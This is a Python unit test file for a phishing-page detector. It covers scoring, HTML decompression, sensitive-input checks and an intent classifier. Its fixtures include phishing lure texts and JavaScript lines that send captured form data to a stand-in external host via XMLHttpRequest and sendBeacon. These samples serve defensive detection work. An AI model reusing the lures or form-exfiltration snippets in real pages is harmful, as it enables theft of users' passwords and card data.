"""Offline routing, decoding and intent checks for the automatic mode."""
from io import BytesIO
import gzip
import importlib.util
import unittest
from unittest.mock import patch
import zlib

from src import layer2_inspector as web, layer3
from src.decision import decide, deep_check_reasons

URL = "https://example.org/"


def page(p2=.1, **kwargs):
    return web.Layer2Report(URL, hostname="example.org", http_status=200, resolved_ip="192.0.2.1",
                            html_length=16, snapshot_html="<p>Welcome</p>", layer2_ml_prob=p2,
                            ssl_valid=True, **kwargs)


def inspect(body, encoding="identity"):
    response = BytesIO(body)
    response.status = 200
    response.geturl = lambda: URL
    response.headers = {"Content-Type": "text/html", "Content-Encoding": encoding}
    with (patch.object(web, "_check_dns", return_value=("192.0.2.1", False)),
          patch.object(web, "_check_ssl", return_value=(True, "", 50, 60)),
          patch.object(web, "build_opener") as opener):
        opener.return_value.open.return_value = response
        return web.inspect_url_layer2(URL, capture_html=True)


class Routing(unittest.TestCase):
    @unittest.skipUnless(importlib.util.find_spec("playwright") and
                         (layer3.MODELS / "minilm/model_quint8_avx2.onnx").exists(),
                         "Requires the optional local renderer and MiniLM")
    def test_auto_renders_local_copy_and_raises_low_score(self):
        html = b'<p>Account disabled. Submit your password immediately.</p><input type=password disabled>'
        r = inspect(gzip.compress(html), "gzip")
        r.layer2_ml_prob = .10
        with patch("src.visual.assets_for") as network:
            result = decide(.10, r)
            network.assert_not_called()
        self.assertLess(result.base, web.WARNING_THRESHOLD)
        self.assertFalse(result.evidence.error, result.evidence.error)
        self.assertEqual(result.level, "high")
        self.assertFalse(r.snapshot_html)

    @patch.object(layer3, "inspect_layer3")
    def test_skip_clear_and_missing(self, deep):
        for p, expected in [(.08, "low"), (.9, "high")]:
            r = page(p)
            self.assertEqual(decide(p, r).level, expected)
            self.assertEqual(r.snapshot_html, "")
        self.assertIsNone(decide(.7, None, mode="url").evidence)
        for mode in ("auto", "full"):
            r = page(.8, fetch_error="HTTP 403")
            self.assertEqual(decide(.12, r, mode=mode).level, "unverified")
            self.assertFalse(r.snapshot_html)
        deep.assert_not_called()

    def test_score_boundaries(self):
        self.assertFalse(deep_check_reasons(.1, page(), .3499, .47))
        self.assertTrue(deep_check_reasons(.1, page(), .35, .47))
        self.assertTrue(deep_check_reasons(.1, page(), .47, .50))
        self.assertFalse(deep_check_reasons(.9, page(.8), .47, .47))

    @patch.object(layer3, "inspect_layer3", return_value=layer3.Evidence(.80, semantic=.9))
    def test_triggers_once_and_releases_html(self, deep):
        for r in [page(.8), page(brand_title_mismatch=True), page(typosquat_similarity=.9),
                  page(has_password_form=True), page(has_sensitive_input=True),
                  page(sensitive_request=True), page(.4)]:
            deep.reset_mock()
            p1 = .4 if r.layer2_ml_prob == .4 else .1
            result = decide(p1, r)
            deep.assert_called_once_with(r, p1, result.base, .47, fetch_assets=False)
            self.assertTrue(result.reasons)
            self.assertEqual(result.level, "high")
            self.assertFalse(r.snapshot_html)

    @patch.object(layer3, "snapshot", side_effect=TimeoutError)
    def test_render_failure_does_not_clear_warnings(self, render):
        for p, expected in [(.1, "review"), (.9, "high")]:
            r = page(p, has_password_form=True)
            result = decide(p, r)
            self.assertEqual(result.score, result.base)
            self.assertTrue(result.evidence.error)
            self.assertEqual(result.level, expected)
            self.assertFalse(r.snapshot_html)

    @patch.object(layer3, "inspect_layer3", return_value=layer3.Evidence(.1779, semantic=.2))
    def test_conflict_and_manual_override(self, deep):
        self.assertEqual(decide(.6616, page(.0594), mode="static").level, "review")
        deep.assert_not_called()
        self.assertEqual(decide(.6616, page(.0594)).level, "review")
        deep.reset_mock()
        r = page()
        result = decide(.1, r, mode="full")
        deep.assert_called_once_with(r, .1, result.base, .47, fetch_assets=True)


class Html(unittest.TestCase):
    def test_compression_invariance(self):
        body = b"<title>Community library</title><script src='/help.js'></script>"
        identity = inspect(body)
        for codec, payload in [("gzip", gzip.compress(body)), ("deflate", zlib.compress(body))]:
            r = inspect(payload, codec)
            self.assertTrue(r.has_web_data)
            self.assertEqual(r.snapshot_html, body.decode())
            self.assertEqual(web.extract_layer2_feature_vector(r), web.extract_layer2_feature_vector(identity))
        large = inspect(gzip.compress(b"<html>" + b"a" * (web.MAX_HTML_BYTES * 2)), "gzip")
        self.assertLessEqual(len(large.snapshot_html), web.MAX_HTML_BYTES)

    def test_unreadable_body(self):
        for codec, body in [("gzip", b"invalid"), ("gzip", gzip.compress(b"<p>Hello</p>")[:-3]),
                            ("br", b"<p>unsupported</p>"), ("identity", b"No markup")]:
            r = inspect(body, codec)
            self.assertFalse(r.has_web_data)
            self.assertEqual(decide(.1, r).level, "unverified")

    def test_sensitive_inputs_and_requests(self):
        for html in ['<input name="otp">', '<input autocomplete="cc-number">',
                     '<input placeholder="Số thẻ">', '<p>Submit your password immediately.</p>']:
            r = inspect(html.encode())
            self.assertTrue(deep_check_reasons(.1, r, .1, .47))
        self.assertFalse(inspect(b'<input type="hidden" name="otp">').has_sensitive_input)

    def test_submission_and_telemetry(self):
        def external(js):
            html = '<input type="password" disabled><script>' + js + '</script>'
            return web.analyze_webpage_content(html, URL)["external_form_action"]
        self.assertTrue(external('let r=new XMLHttpRequest(); r.open("POST","//other.invalid"); r.send(formData);'))
        self.assertTrue(external('navigator.sendBeacon("//other.invalid", new FormData(form))'))
        self.assertFalse(external('navigator.sendBeacon("//other.invalid", "pageview")'))
        self.assertFalse(external('navigator.sendBeacon("/local", new FormData(form))'))
        self.assertFalse(external('r.open("POST","//other.invalid"); z.send(formData);'))

    def test_guidance_and_threats(self):
        for text, expected in [
            ("Khi đăng nhập, nhập mã OTP và nếu sai 5 lần tài khoản sẽ bị khóa.", False),
            ("Cơ quan chức năng cảnh báo chiêu trò yêu cầu nhập mã OTP để tránh bị khóa tài khoản.", False),
            ("Account disabled. Submit your password immediately.", True),
            ("Your account is suspended. Please enter your card number to reactivate.", True),
            ("Your account is suspended, please enter your card number to reactivate.", True),
        ]:
            with self.subTest(text=text):
                self.assertEqual(layer3.direct_pressure(text), expected)
                if (layer3.MODELS / "minilm/model_quint8_avx2.onnx").exists():
                    self.assertEqual(layer3.intent(text)[1], expected)
